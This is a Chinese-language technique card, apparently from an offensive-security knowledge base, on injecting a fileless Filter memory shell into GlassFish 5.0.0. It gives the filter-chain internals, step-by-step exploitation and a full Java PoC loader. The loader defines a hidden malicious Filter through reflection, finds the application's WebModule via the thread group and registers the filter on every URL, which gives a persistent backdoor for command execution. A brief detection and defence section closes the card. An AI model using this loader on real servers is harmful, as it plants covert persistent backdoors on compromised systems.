---
id: web-java-component-glassfish-filter-memshell-webmodule
title: GlassFish Filter 内存马：线程组定位 WebModule 后注入 filterDefs/filterMaps/filterConfigs 动态注册恶意 Filter
type: scenario
domain: web
path: web/java/component
technique: glassfish-webmodule-filter-memshell
aliases:
- GlassFish 内存马
- GlassFish Filter 内存马
- WebModule 注入 Filter
- com.sun.enterprise.web.WebModule
- ContainerBackgroundProcessor 取 WebModule
- GlassFish ApplicationFilterConfig 注入
tags:
- java
- glassfish
- memshell
- filter
- webmodule
- standardcontext
- defineclass
- persistence
cve: []
severity: high
confidence: medium
status: verified
affected_versions: GlassFish 5.0.0（原文环境）
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V756
  verified_at: '2026-11-14T13:54:20+08:00'
  notes: 已对照原文与全部23张图核对：图01 HelloFilter 源码、图02-04 StandardWrapperValve.invoke→filterChain.doFilter 调用栈、图05-07 createFilterChain/findFilterMaps/findFilterConfig 流程、图08-09 WebModule 的 filterConfigs/filterDefs/filterMaps、图10-16 WebPipeline→WebModule.start→StandardContext.start→filterStart(clear+put ApplicationFilterConfig)→addFilterDef、图17 WebModule.addFilterMap、图18-20 线程组 target→this$0 取得 WebModule、图21 两个 ContainerBackgroundProcessor 线程（StandardContext[] 与 StandardContext[/GlassFish-1]）印证多应用选错坑、图22-23 应用页面正常展示，均与卡片一致。修正两处：原文 GetWebContent 片段在取 this$0 前提前 return target（后续不可达，照抄会得到 ContainerBackgroundProcessor），卡内 PoC 已按正确 target→this$0 逻辑并新增说明；步骤 6 由 EnumSet 改为与原文一致的 HashSet 表述。dedup：top 候选 tomcat-dynamic-filter-memshell(0.9287, likely_duplicate/append_scenario)，核对非同一利用链——容器为 GlassFish fork 的 com.sun.enterprise.web.WebModule、上下文经线程组获取、手工 filterConfigs.put 不调用 filterStart、且有多应用选错坑，与 Tomcat 卡的 classloader 取 context + addFilterMapBefore/filterStart 明显不同，库内惯例按容器分卡（Resin/Jetty/WebSphere 均独立），保留两卡；dedup
    唯一 duplicate 为自身，dup-scan 无涉及 pair。affected_versions 按原文前言显式『Glassfish5.0.0』保留 GlassFish 5.0.0（原文环境）。未验证点：原文无恶意 Filter 命令回显截图，未复现；其他 GlassFish 版本类结构需适配。
---

## 一句话结论

在 GlassFish 5.0.0 上拿到任意 Java 代码执行后，可遍历当前线程组的 `ContainerBackgroundProcessor[...StandardHost...]` 线程反射拿到目标应用的 `com.sun.enterprise.web.WebModule`（`StandardContext` 子类），再向它的 `filterDefs`/`filterMaps` 注册恶意 FilterDef/FilterMap，并反射构造 `ApplicationFilterConfig(webModule, filterDef)` 直接放入 `filterConfigs`，即可在不改 web.xml、不落文件的情况下把恶意 Filter 挂进请求链，形成随请求触发的内存马。

## 原理

- **GlassFish 的 Filter 调用链与 Tomcat 同源**：请求进入后 `org.apache.catalina.core.StandardWrapperValve.invoke()` 调用 `ApplicationFilterFactory.createFilterChain(request, wrapper, servlet)`；该方法取 `StandardContext context = (StandardContext)wrapper.getParent()`，通过 `context.findFilterMaps()` 拿到 `filterMaps`，逐条判断 `filterMap.getDispatcherTypes().contains(dispatcher)` 与 URL 模式匹配（`matchFiltersURL`）或 servlet 名匹配（`matchFiltersServlet`），匹配后用 `context.findFilterConfig(filterMap.getFilterName())` 取 `ApplicationFilterConfig` 并 `filterChain.addFilter(...)`，最后 `filterChain.doFilter(hreq, hres)` 执行。也就是说**只要往 context 的 filterMaps 与 filterConfigs 两个结构中写入条目，恶意 Filter 就会在后续请求中生效**。
- **WebModule 即 context**：GlassFish 使用自己 fork 的 Tomcat 内核，`com.sun.enterprise.web.WebModule` 继承 `org.apache.catalina.core.StandardContext`，调试器中该对象的 `filterConfigs`（Map）、`filterDefs`（Map）、`filterMaps`（List）就是 Filter 链所需的全部注册表。`WebPipeline` 构造器里执行 `this.webModule = (WebModule)container`，把 WebModule 保存在 pipeline 中，随容器对象图可达。
- **正常启动流程**：`WebModule.start()` 中 `super.start()` 进入 `StandardContext.start()`，其中调用 `filterStart()`：先 `this.filterConfigs.clear()`，再遍历 `this.filterDefs`，对每个 `<filterName, FilterDef>` 执行 `filterConfigs.put(name, new ApplicationFilterConfig(this, filterDef))`。而 `StandardContext.addFilterDef(FilterDef)`、`WebModule.addFilterMap(FilterMap)` 都是运行期可调用的公开方法——这正是内存马注入的两个入口。
- **注入方式（与 Tomcat 卡的差异）**：本文不调用 `filterStart()`（它只按 filterDefs 重建 filterConfigs，且会先 clear），而是手工完成等价动作：`webModule.addFilterDef(filterDef)` 写入定义；反射取 `org.apache.catalina.core.ApplicationFilterConfig` 构造器 `newInstance(webModule, filterDef)` 后直接 `filterConfigs.put(filterName, config)`；再用 `FilterMap` 设置 `urlPattern`（如 `/*`）、`filterName` 与 `DispatcherType.REQUEST` 后 `webModule.addFilterMap(filterMap)`。恶意 Filter 类可用 `Thread.currentThread().getContextClassLoader().loadClass(name)` 加载，类仅在 base64 中时反射 `ClassLoader.defineClass(byte[], int, int)` 先定义进 TCCL（原文加载器继承 `AbstractTranslet`，便于经 TemplatesImpl 反序列化入口触发）。
- **获取 WebModule 的线程组技巧**：当前请求线程的 `group`（ThreadGroup）→ `threads` 数组，找到名字同时包含 `ContainerBackgroundProcessor` 与 `StandardHost` 的后台线程，反射其 `target` 字段（`ContainerBase$ContainerBackgroundProcessor` 内部类），再取内部类 `this$0` 即所属容器 `WebModule`。之所以取 WebModule 而非 StandardContext：整个 Filter 运行过程中起作用的就是当前线程里的 WebModule 对象，调用到的 StandardContext 方法由继承关系提供。
- **命中目标应用的关键坑**：GlassFish 启动后线程组中能取到 WebModule 的线程有两处——内置 ROOT 服务与用户部署的应用各一个。若选中 ROOT 的 WebModule，注入会“成功”但 Filter 挂在错误的应用上，路径不对、内存马无法连接；需按线程名中的 `StandardHost[server].StandardContext[/应用名]` 或调试确认目标应用的 WebModule。
- **隐蔽性与生命周期**：注册只在 JVM 堆内，web.xml 与部署目录无变化；随 GlassFish 进程重启消失，但运行期传统文件查杀不可见，需遍历 `WebModule.filterDefs/filterMaps/filterConfigs` 才能发现。

## 触发条件

- 目标为 GlassFish 5.0.0（原文环境；其他版本字段名与类结构可能随 fork 的 Tomcat 内核版本变化，需按版本适配）。
- 攻击者已能在目标 Web 应用内执行任意 Java 代码（反序列化、表达式注入、上传 JSP 等），作为内存马加载器入口。
- 线程组中能取到目标应用的 `ContainerBackgroundProcessor` 线程（应用已启动），且线程名包含 `ContainerBackgroundProcessor` 与 `StandardHost`。
- 目标未通过 RASP/安全管理器拦截 `ClassLoader.defineClass`、`ApplicationFilterConfig` 构造器与 `addFilterDef/addFilterMap` 调用。
- 注入的 filterName 与 URL 未被目标应用占用；多应用环境中必须选中正确的 WebModule。

## 利用步骤

1. 确认环境为 GlassFish，且在应用内已有代码执行入口（原文加载器为 `AbstractTranslet` 子类，可由 TemplatesImpl 反序列化触发）。
2. 加载恶意 Filter：优先 `TCCL.loadClass(filterClassName).newInstance()`；类只以 base64 存在时反射 `ClassLoader.defineClass(byte[], int, int)` 定义到 TCCL。
3. 取 WebModule：从当前线程 `group` → `threads` 遍历，匹配线程名含 `ContainerBackgroundProcessor` 与 `StandardHost` 者，`target` → `this$0` 得到 `WebModule`；多应用时核对线程名中的 context path，选中目标应用的 WebModule。
4. 构造 `FilterDef`：`setFilterName("HFilter")`、`setFilterClass(恶意Filter类)`。
5. 反射 `ApplicationFilterConfig` 的所有构造器（`getDeclaredConstructors()`）、`setAccessible(true)`，以 `(webModule, filterDef)` 实例化，并 `filterConfigs.put(filterName, config)`。
6. 构造 `FilterMap`：`setURLPattern("/*")`、`setFilterName(filterName)`、`setDispatcherTypes(包含 `DispatcherType.REQUEST` 的 Set，原文用 `HashSet`）。
7. `webModule.addFilterDef(filterDef)` 与 `webModule.addFilterMap(filterMap)` 完成注册。
8. 访问目标应用任意 URL 验证恶意 Filter 的逻辑被执行（原文以注入成功后的 Filter 链调试与正常页面行为验证；未展示恶意 Filter 的命令回显截图）。

## PoC

```java
public class GlassFishFilterLoader extends AbstractTranslet {
    private static WebModule webModule = null;
    private static String filterName = "HFilter";
    private static String filterClassName = "com.cause.server.HFilter";
    private static String url = "/*";

    private static synchronized void LoadFilter() throws Exception {
        try {
            Thread.currentThread().getContextClassLoader().loadClass(filterClassName).newInstance();
        } catch (Exception e) {
            Method a = ClassLoader.class.getDeclaredMethod("defineClass",
                    byte[].class, Integer.TYPE, Integer.TYPE);
            a.setAccessible(true);
            byte[] b = new BASE64Decoder().decodeBuffer("恶意filter.class|base64");
            a.invoke(Thread.currentThread().getContextClassLoader(), b, 0, b.length);
        }
    }

    private static synchronized void GetWebContent() throws Exception {
        Thread thread = Thread.currentThread();
        Object group = GetField(thread, "group");                       // Thread.threadGroup
        Thread[] threads = (Thread[]) GetField(group, "threads");       // ThreadGroup.threads
        for (Thread t : threads) {
            if (t.getName().contains("ContainerBackgroundProcessor")
                    && t.getName().contains("StandardHost")) {
                Object target = GetField(t, "target");                  // ContainerBackgroundProcessor
                webModule = (WebModule) GetField(target, "this$0");     // 所属 WebModule
                break;
            }
        }
    }

    private static synchronized void InjectFilter() throws Exception {
        Class HFilter = Thread.currentThread().getContextClassLoader()
                .loadClass(filterClassName);

        FilterDef filterDef = new FilterDef();
        filterDef.setFilterName(filterName);
        filterDef.setFilterClass(HFilter);

        Constructor<?>[] constructor = Class.forName(
                "org.apache.catalina.core.ApplicationFilterConfig")
                .getDeclaredConstructors();
        constructor[0].setAccessible(true);
        Object applicationFilterConfig = constructor[0].newInstance(webModule, filterDef);
        Map filterConfigs = (Map) GetField(webModule, "filterConfigs");
        filterConfigs.put(filterName, applicationFilterConfig);

        FilterMap filterMap = new FilterMap();
        filterMap.setURLPattern(url);
        filterMap.setFilterName(filterName);
        HashSet<DispatcherType> set = new HashSet();
        set.add(DispatcherType.REQUEST);
        filterMap.setDispatcherTypes(set);

        webModule.addFilterDef(filterDef);
        webModule.addFilterMap(filterMap);
    }

    public GlassFishFilterLoader() {
        try { LoadFilter(); GetWebContent(); InjectFilter(); }
        catch (Exception e) { e.printStackTrace(); }
    }

    static { new GlassFishFilterLoader(); }
}
```

`GetField` 为沿类继承层级 `getDeclaredField + setAccessible` 的反射工具方法；恶意 HFilter 在 `doFilter` 中按请求参数触发命令执行/回连，无参数时 `chain.doFilter` 放行以保持正常业务。原文另给出了 java-object-searcher 的对象搜索写法（以 `com.sun.enterprise.web.WebModule` 为关键字从线程对象图 BFS 找 WebModule），可作调试期替代定位手段。注意：原文贴出的 GetWebContent 片段在取 `this$0` 之前有一个提前的 `return target;`，使后续代码不可达，照抄会返回 `ContainerBackgroundProcessor` 而非 WebModule；卡内 PoC 已按正确逻辑（`target` → `this$0` → WebModule，与文中 java-object-searcher 的对象链一致）书写。

## 变体与关联

- **同内核兄弟卡**：GlassFish 的 Filter 注册表来自 fork 的 Tomcat 内核，与 `[[web-java-component-tomcat-dynamic-filter-memshell]]`（StandardContext.addFilterDef/addFilterMapBefore/filterStart）原理相近，但本卡不调用 `filterStart`、改用线程组取 WebModule 且需处理多应用选错上下文的问题；与 `[[web-java-component-resin-filter-memshell-webapp-addfiltermapping]]`、`[[web-java-classloader-websphere-filter-memshell-chaincache-filterwrappers]]`、Jetty 系列 Filter 内存马均为不同容器实现，注入点各异。
- **上下文获取变体**：也可用请求对象回溯（如 `request.getServletContext()` 反射内部字段）或 c0ny1/java-object-searcher 从线程对象图搜索 `WebModule`；线程组方式无需请求上下文，适合在任意可执行点注入。
- **类加载落点**：`defineClass` 必须落在目标应用的 Web 类加载器上（请求线程 TCCL 通常是），否则容器之后 `loadClass` 实例化恶意 Filter 时可能因类不可见而失败，参见 `[[web-java-classloader-memshell-webapp-loader-selection]]`。
- **同容器其他类型**：同一 WebModule 对象还可操作 Servlet（Wrapper）、Listener 注册表与 Pipeline Valve，形成 Servlet/Listener/Valve 型内存马；本卡仅覆盖 Filter 链。
- **入口配合**：本技术通常接在反序列化（TemplatesImpl 加载 AbstractTranslet 加载器）、表达式注入或 JSP 上传之后，作为无文件持久化后门；重启即失效，可配合定时任务重复注入。

## 检测与防御

- 检测：运行期遍历各 `WebModule` 的 `filterDefs`/`filterMaps`/`filterConfigs`，出现 web.xml/注解中不存在的 filterName 或 `/*` 映射即告警；JVM 类列表中存在无对应 class 文件/无 CodeSource 的 Filter 类；监控 `ClassLoader.defineClass`、`ApplicationFilterConfig` 构造器反射调用以及 `addFilterDef`/`addFilterMap` 的运行期调用。
- 流量侧：同一应用任意 URL 带固定参数（如 cmd/exec）产生命令输出；无参数请求页面正常，需结合行为链判断。
- 防御：修复上游代码执行入口（反序列化/表达式注入/上传），部署 RASP 或 Java Agent 内存马扫描（arthas、copagent、java-memshell-scanner 等）巡检 Filter/Servlet/Listener/Valve 注册表；限制反射访问 `com.sun.enterprise.web.*` 与 `org.apache.catalina.core.*` 私有字段；进程重启可清除注入，但上线前应完成排查。
